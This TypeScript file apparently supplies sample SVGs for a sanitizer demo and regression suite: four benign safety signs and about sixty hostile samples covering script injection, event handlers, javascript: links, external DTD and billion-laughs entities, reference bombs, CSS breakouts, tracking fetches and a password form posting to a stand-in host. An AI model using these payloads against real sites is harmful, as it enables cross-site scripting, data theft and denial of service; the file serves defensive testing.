/**
 * Sample SVGs used by the demo picker and by the browser regression suite.
 *
 * Every hostile sample targets one attack class. The `benign` samples exist to
 * prove that ordinary signage survives with geometry, gradients and text.
 */

export interface Sample {
  id: string;
  title: string;
  group: 'safe' | 'hostile';
  /** Attack category in Chinese, shown as a chip in the UI. */
  tag?: string;
  source: string;
}

const SAFE_SIGN = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"
     viewBox="0 0 240 240" width="240" height="240" role="img" aria-label="当心机械伤人">
  <style>
    .plate { fill: #ffcc00; stroke: #1a1a1a; stroke-width: 5; }
    .glyph { fill: #1a1a1a; }
    .label { font-family: "Noto Sans SC", sans-serif; font-size: 17px; fill: #111; }
    .label-em { letter-spacing: 2px; }
    @media (min-width: 120px) { .plate { stroke-width: 6; } }
    @keyframes breathe { from { opacity: 0.75; } to { opacity: 1; } }
    .pulse { animation: breathe 2.6s ease-in-out infinite alternate; }
  </style>
  <defs>
    <linearGradient id="plateGrad" x1="0" y1="0" x2="1" y2="1">
      <stop offset="0" stop-color="#ffe266"/>
      <stop offset="1" stop-color="#f7b500"/>
    </linearGradient>
    <pattern id="hatch" width="10" height="10" patternUnits="userSpaceOnUse">
      <rect width="10" height="10" fill="#f2f2f2"/>
      <path d="M0 0 L10 10" stroke="#c7c7c7" stroke-width="1.5"/>
    </pattern>
    <filter id="soft" x="-10%" y="-10%" width="120%" height="120%">
      <feGaussianBlur stdDeviation="1.4" result="blur"/>
      <feDropShadow dx="2" dy="2" stdDeviation="2" flood-opacity="0.35"/>
    </filter>
    <clipPath id="round"><rect x="10" y="10" width="220" height="220" rx="24"/></clipPath>
  </defs>
  <g clip-path="url(#round)">
    <rect x="0" y="0" width="240" height="240" fill="url(#hatch)"/>
    <path id="plate" class="plate pulse" d="M120 18 L226 214 L14 214 Z" transform="translate(0 -4)" fill="url(#plateGrad)" filter="url(#soft)"/>
    <g class="glyph" transform="translate(120 158)">
      <circle cx="-34" cy="-34" r="13"/>
      <rect x="-8" y="-24" width="16" height="42" rx="6"/>
      <path d="M-30 -12 L-8 -20 L8 -14 L30 -4 L26 14 L2 6 L-4 26 L-24 26 L-18 6 Z"/>
      <path d="M14 -34 L40 -18 L34 -2 L10 -18 Z"/>
    </g>
    <text x="120" y="205" text-anchor="middle" class="label label-em">当心机械伤人</text>
    <use xlink:href="#plate" x="0" y="0" opacity="0" />
  </g>
</svg>`;

const SAFE_FIRE = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 220 220" width="220" height="220">
  <defs>
    <radialGradient id="flame" cx="0.5" cy="0.75" r="0.7">
      <stop offset="0" stop-color="#fff3b0"/>
      <stop offset="0.45" stop-color="#ffb703"/>
      <stop offset="1" stop-color="#d00000"/>
    </radialGradient>
    <filter id="glow"><feGaussianBlur stdDeviation="2.5" result="b"/><feMerge><feMergeNode in="b"/><feMergeNode in="SourceGraphic"/></feMerge></filter>
  </defs>
  <rect x="0" y="0" width="220" height="220" rx="18" fill="#fff" stroke="#d00000" stroke-width="6"/>
  <path d="M110 168 C70 168 48 138 58 104 C68 70 96 52 110 22 C124 52 152 70 162 104 C172 138 150 168 110 168 Z"
        fill="url(#flame)" filter="url(#glow)"/>
  <text x="110" y="205" text-anchor="middle" font-family="sans-serif" font-size="15" fill="#7f0000">禁止烟火</text>
</svg>`;

const SAFE_EVAC = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 240 160" width="240" height="160">
  <style>
    .bg { fill: #1b7f3b; }
    .arrow { fill: #ffffff; }
    .txt { fill: #ffffff; font-family: sans-serif; font-size: 16px; letter-spacing: 1px; }
    #route { stroke: #ffe066; stroke-width: 4; stroke-dasharray: 8 6; fill: none; }
  </style>
  <rect class="bg" x="0" y="0" width="240" height="160"/>
  <path id="route" d="M18 118 H 96 Q 118 118 118 96 V 48 H 176"/>
  <path class="arrow" d="M170 32 L206 48 L170 64 Z"/>
  <circle cx="34" cy="52" r="10" fill="#fff"/>
  <path d="M34 64 L34 92 M34 74 L52 80 M34 76 L18 84 M34 92 L24 112 M34 92 L46 112" stroke="#fff" stroke-width="3" fill="none"/>
  <text class="txt" x="18" y="146">疏散通道 · EVACUATION</text>
</svg>`;

const SAFE_LABEL = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 320 120" width="320" height="120">
  <defs>
    <linearGradient id="tagBg" x1="0" x2="0" y2="1">
      <stop offset="0" stop-color="#0e3f7f"/><stop offset="1" stop-color="#0a2a55"/>
    </linearGradient>
  </defs>
  <rect x="4" y="4" width="312" height="112" rx="10" fill="url(#tagBg)"/>
  <path d="M28 34 h56 v18 h-56 z M28 62 h84 v18 h-84 z" fill="#e8f1ff" opacity="0.9"/>
  <path d="M196 30 l30 30 l-30 30" stroke="#5ad1ff" stroke-width="6" fill="none" stroke-linejoin="round"/>
  <text x="196" y="98" font-family="sans-serif" font-size="14" fill="#9fd8ff" text-anchor="middle">安全出口 2 号门</text>
</svg>`;

/** Hostile samples, one per attack family (plus a few layered ones). */
const hostile = (id: string, title: string, tag: string, body: string): Sample => ({
  id,
  title,
  group: 'hostile',
  tag,
  source: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 200 200" width="200" height="200">${body}</svg>`,
});

export const SAMPLES: Sample[] = [
  { id: 'safe-sign', title: '当心机械伤人（渐变 + 图案 + 滤镜 + 中文）', group: 'safe', source: SAFE_SIGN },
  { id: 'safe-fire', title: '禁止烟火（径向渐变 + 发光滤镜）', group: 'safe', source: SAFE_FIRE },
  { id: 'safe-evac', title: '疏散通道（虚线路由 + 样式表）', group: 'safe', source: SAFE_EVAC },
  { id: 'safe-label', title: '安全出口标牌（深色渐变 + 图标）', group: 'safe', source: SAFE_LABEL },

  hostile('x-script', '内联 script 节点', '脚本节点', `<script>window.parent.__pwned = 1; document.title='pwned'</script><rect x="20" y="20" width="160" height="160" fill="#c33"/>`),
  hostile('x-script-cdata', 'script 包裹 CDATA', '脚本节点', `<script><![CDATA[alert("xss")]]></script><circle cx="100" cy="100" r="60" fill="#3a6"/>`),
  hostile('x-onload', '根节点 onload 事件', '事件属性', `<g onload="window.top.__pwned=1"><rect width="100" height="100" fill="#999"/></g>`),
  hostile('x-onclick', '图形 onclick/onmouseover', '事件属性', `<rect x="10" y="10" width="120" height="120" fill="#48f" onclick="alert(1)" onmouseover="alert(2)" onfocus="alert(3)"/>`),
  hostile('x-animate-href', 'SMIL 动画篡改 href', '动画劫持', `<rect id="r" width="80" height="80" fill="#f80"/><animate xlink:href="#r" attributeName="href" values="javascript:alert(1)" dur="1s" fill="freeze"/><set attributeName="onload" to="alert(2)"/>`),
  hostile('x-animate-transform', 'animateTransform + 事件属性', '动画劫持', `<g><rect width="60" height="60" fill="#0af"/><animateTransform attributeName="transform" type="rotate" from="0" to="360" dur="2s" onbegin="alert(1)"/></g>`),
  hostile('x-foreign', 'foreignObject 嵌 HTML', '外来 HTML', `<foreignObject x="10" y="10" width="180" height="180"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil.example/frame"></iframe><script>alert('fo')</script></body></foreignObject>`),
  hostile('x-iframe', 'SVG 内嵌 iframe', '嵌入对象', `<iframe src="https://evil.example/"></iframe><rect width="50" height="50" fill="#a00"/>`),
  hostile('x-object', 'object/embed 嵌入', '嵌入对象', `<object data="https://evil.example/x.swf" type="application/x-shockwave-flash"></object><embed src="https://evil.example/y" type="text/html"/>`),
  hostile('x-img-external', 'image 外部探针', '外部资源', `<image href="https://evil.example/pixel.png" x="10" y="10" width="150" height="150"/><rect width="20" height="20" fill="#fff"/>`),
  hostile('x-img-relative', 'image 相对路径探针', '外部资源', `<image xlink:href="/files/evil.svg" width="100" height="100"/>`),
  hostile('x-image-data-html', 'image 使用 data:text/html', '危险协议', `<image href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" width="80" height="80"/>`),
  hostile('x-link-js', 'javascript: 协议链接', '危险协议', `<a xlink:href="javascript:alert(document.domain)"><rect width="120" height="60" fill="#e33"/></a>`),
  hostile('x-link-external', '链接外跳', '外部资源', `<use href="https://evil.example/sprite.svg#icon" x="20" y="20"/><rect width="30" height="30" fill="#555"/>`),
  hostile('x-style-import', 'CSS @import 外联', '外部样式', `<style>@import url(https://evil.example/evil.css); .x { fill: red; }</style><rect class="x" width="90" height="90"/>`),
  hostile('x-style-global', 'CSS 全局污染 body/html', '样式穿透', `<style>body { background: red !important; } html { display: none !important; } div { color: #f00; } * { box-sizing: border-box; }</style><rect width="60" height="60" fill="#0c0"/>`),
  hostile('x-style-escaped', 'CSS 转义选择器逃逸', '样式穿透', `<style>\\62 ody { background:#000 } .x\\{position:fixed\\;inset:0\\;background:red} { opacity:1 }</style><rect width="40" height="40"/>`),
  hostile('x-style-position', 'CSS position/z-index 劫持', '样式穿透', `<style>.evil { position: fixed; inset: 0; z-index: 2147483647; background: rgba(255,0,0,.2); }</style><rect class="evil" width="10" height="10"/>`),
  hostile('x-style-behavior', 'CSS behavior/expression', '样式穿透', `<style>.b { behavior: url(#default#time2); } .e { filter: progid:DXImageTransform.Microsoft.gradient(); }</style><rect class="b e" width="50" height="50"/>`),
  hostile('x-inline-expression', '行内 style expression', '样式穿透', `<rect width="80" height="80" style="width: expression(alert(1)); background: url(javascript:alert(2)); position: fixed"/>`),
  hostile('x-inline-cursor', '行内 cursor url 外联', '外部资源', `<rect width="100" height="100" style="cursor: url(https://evil.example/cur.ani), auto; fill: #456"/>`),
  hostile('x-css-url-external', 'CSS url() 外链', '外部资源', `<style>.bg{ fill: url(https://evil.example/g.svg#f); stroke: url(/x.svg#s); }</style><rect class="bg" width="70" height="70"/>`),
  hostile('x-css-anim-remote', 'CSS 动画名 + 远程资源', '动画劫持', `<style>@keyframes slide { to { transform: translateX(200px); } } .a { animation: slide 1s infinite; background: url(https://evil.example/bg.png); }</style><rect class="a" width="40" height="40"/>`),
  hostile('x-keyframes-escape', '关键帧名注入', '动画劫持', `<style>@keyframes "x {} body{background:red}" { from { opacity: 1 } }</style><rect width="20" height="20"/>`),
  hostile('x-cdata-escape', 'CDATA 提前闭合逃逸', 'CDATA 逃逸', `<style><![CDATA[ .safe{fill:#0a0} ]]]]><![CDATA[><rect onload="alert(1)"/> ]]></style><rect width="40" height="40"/>`),
  hostile('x-cdata-script', 'CDATA 文本夹带脚本', 'CDATA 逃逸', `<desc><![CDATA[</desc><script>alert(1)</script><desc>]]></desc><circle cx="100" cy="100" r="70" fill="#0aa"/>`),
  hostile('x-doctype', '外部 DTD 实体', 'DTD 实体', `<!DOCTYPE svg SYSTEM "https://evil.example/evil.dtd"><rect width="50" height="50" fill="#ccc"/>`),
  hostile('x-entity-bomb', 'billion laughs 实体膨胀', 'DTD 实体', `<!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]><text x="10" y="50">&d;</text>`),
  hostile('x-self-cycle', 'use 自引用', '环状引用', `<defs><g id="loop"><use href="#loop"/><rect width="20" height="20"/></g></defs><use href="#loop"/>`),
  hostile('x-2cycle', 'use 双向环', '环状引用', `<defs><g id="a"><use href="#b"/><rect width="30" height="30" fill="#abc"/></g><g id="b"><use href="#a"/></g></defs><use href="#a" x="50" y="50"/>`),
  hostile('x-pattern-cycle', '图案/遮罩环引用', '环状引用', `<defs><pattern id="p1" patternUnits="userSpaceOnUse" width="10" height="10"><rect fill="url(#p2)" width="10" height="10"/></pattern><pattern id="p2" patternUnits="userSpaceOnUse" width="10" height="10"><rect fill="url(#p1)" width="10" height="10"/></pattern><mask id="m1"><use href="#m2"/></mask><mask id="m2"><use href="#m1"/></mask></defs><rect width="100" height="100" fill="url(#p1)" mask="url(#m1)"/>`),
  hostile('x-use-bomb', '指数级 use 展开', '引用炸弹', `<defs><g id="b0"><rect width="6" height="6" fill="#333"/></g>${Array.from({ length: 60 }, (_, i) => `<g id="b${i + 1}">${Array.from({ length: 6 }, () => `<use href="#b${i}"/>`).join('')}</g>`).join('')}</defs><use href="#b7"/><use href="#b60"/>`),
  hostile('x-use-offsite', 'use 引用外部 sprite', '外部资源', `<use href="//evil.example/sprite.svg#icon" width="64" height="64"/><rect width="10" height="10"/>`),
  hostile('x-filter-feimage', '滤镜 feImage 远程取图', '外部资源', `<filter id="f"><feImage href="https://evil.example/track.png" result="i"/><feBlend in="SourceGraphic" in2="i" mode="multiply"/></filter><rect width="80" height="80" fill="#f90" filter="url(#f)"/>`),
  hostile('x-marker-url', 'marker/filter 外部 url', '外部资源', `<path d="M10 10 L150 150" stroke="#000" marker-start="url(https://evil.example/m.svg#a)" stroke-width="3"/>`),
  hostile('x-html-entity-in-attr', '属性内实体混淆协议', '危险协议', `<rect href="jav&#x61;script:alert(1)" width="50" height="50" fill="#0f0"/><g xlink:href="&#106;avascript:alert(2)"/>`),
  hostile('x-namespace-prefix', '非 SVG 命名空间元素', '命名空间', `<foo:evil xmlns:foo="http://evil.example/ns"><rect width="30" height="30"/></foo:evil>`),
  hostile('x-processing', '处理指令注入', '处理指令', `<?xml-stylesheet type="text/css" href="https://evil.example/evil.css"?><rect width="40" height="40" fill="#444"/>`),
  hostile('x-meta-in-svg', 'meta/link 注入', '嵌入对象', `<meta http-equiv="refresh" content="0;url=https://evil.example/"/><link rel="stylesheet" href="https://evil.example/x.css"/><rect width="30" height="30"/>`),
  hostile('x-srcdoc', 'srcdoc 属性注入', '嵌入对象', `<svg><iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"/><rect width="20" height="20"/></svg>`),
  hostile('x-form', '表单与输入控件', '嵌入对象', `<form action="https://evil.example/steal"><input name="password"/><button type="submit">Submit</button></form><rect width="20" height="20"/>`),
  hostile('x-xlink-show', 'xlink:show 导航组合', '外部资源', `<use xlink:href="https://evil.example/x.svg#p" xlink:show="new" width="100" height="100"/>`),
  hostile('x-large-text', '超大文本节点', '资源上限', `<text x="0" y="40">${'A'.repeat(9000)}</text>`),
  hostile('x-deep-nest', '深层嵌套 svg/g', '资源上限', `${'<g>'.repeat(50)}<rect width="20" height="20" fill="#abc"/>${'</g>'.repeat(50)}`),
  hostile('x-deep-bomb', '超深嵌套 70 层', '资源上限', `${'<g>'.repeat(70)}<rect width="10" height="10"/>${'</g>'.repeat(70)}`),
  hostile('x-event-dyn', '动态事件属性拼接', '事件属性', `<rect width="60" height="60" fill="#315" onmouseenter="eval(atob('YWxlcnQoMSk='))" onwheel="fetch('https://evil.example/k')"/>`),
  hostile('x-css-font-remote', 'CSS 字体外链', '外部字体', `<style>@font-face{font-family:evil;src:url(//evil.example/f.woff)} .f{font-family:evil}</style><text class="f" x="10" y="40">X</text>`),
  hostile('x-svg-namespace-html', 'XHTML 命名空间根', '命名空间', `<svg xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script><rect width="30" height="30"/></svg>`),
  hostile('x-entity-remote-attr', '外部实体属性引用', 'DTD 实体', `<!DOCTYPE svg [<!ENTITY ext SYSTEM "https://evil.example/e.txt">]><rect width="40" height="40" fill="&ext;"/>`),
  hostile('x-malformed-tag', '畸形标签闭合', '畸形文档', `<rect width="50" height="50" onload="alert(1)" fill="#f00"`),
  hostile('x-css-fs', 'CSS 大小写混淆事件', '属性混淆', `<rect ONLOAD="alert(1)" OnClick="alert(2)" width="40" height="40" fill="#6a0"/>`),
  hostile('x-entity-laughs-short', '短实体膨胀', 'DTD 实体', `<!DOCTYPE svg [<!ENTITY e "&#60;script&#62;alert(1)&#60;/script&#62;">]><desc>&e;</desc><rect width="40" height="40"/>`),
  hostile('x-data-image-svg', 'image 内嵌 svg data', '不安全 data URI', `<image href="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=" width="60" height="60"/>`),
  hostile('x-font-face', 'CSS @font-face 远程字体', '外部字体', `<style>@font-face { font-family: evil; src: url(https://evil.example/evil.woff2); } .t { font-family: evil; }</style><text class="t" x="10" y="40">文本</text>`),
  hostile('x-numeric-overflow', '坐标数值溢出', '数值溢出', `<rect x="1e999" y="-1e999" width="1e999" height="50" fill="#08f"/><circle r="1e999" fill="#f08"/>`),
  hostile('x-filter-chain', '滤镜链滥用', '滤镜滥用', `<filter id="f">${Array.from({ length: 64 }, () => '<feGaussianBlur stdDeviation="2"/>').join('')}</filter><rect width="60" height="60" fill="#0a8" filter="url(#f)"/>`),
  hostile('x-dup-id', '重复 id 冲突', '重复标识', `<defs><linearGradient id="dup"><stop offset="0" stop-color="#000"/></linearGradient><linearGradient id="dup"><stop offset="1" stop-color="#fff"/></linearGradient></defs><rect width="60" height="60" fill="url(#dup)"/>`),
  hostile('x-style-tag-breakout', 'style 内结束标签逃逸', '样式穿透', `<style>.x{background:red}</style><rect width="40" height="40"/><style>.y{fill:blue}</style ><text y="50">ok</text>`),
  hostile('x-inline-important', '行内 important 全局覆盖', '样式穿透', `<rect width="80" height="80" style="fill: #0a0 !important; position: fixed !important; top: 0; left: 0; width: 100vw; height: 100vh"/>`),
  hostile('x-unclosed', '未闭合标签', '畸形文档', `<rect width="50" height="50"><g>`),
];

export const SAFE_SAMPLES = SAMPLES.filter((s) => s.group === 'safe');
export const HOSTILE_SAMPLES = SAMPLES.filter((s) => s.group === 'hostile');

/** Force the hostile samples list to re-evaluate: keep the export order. */
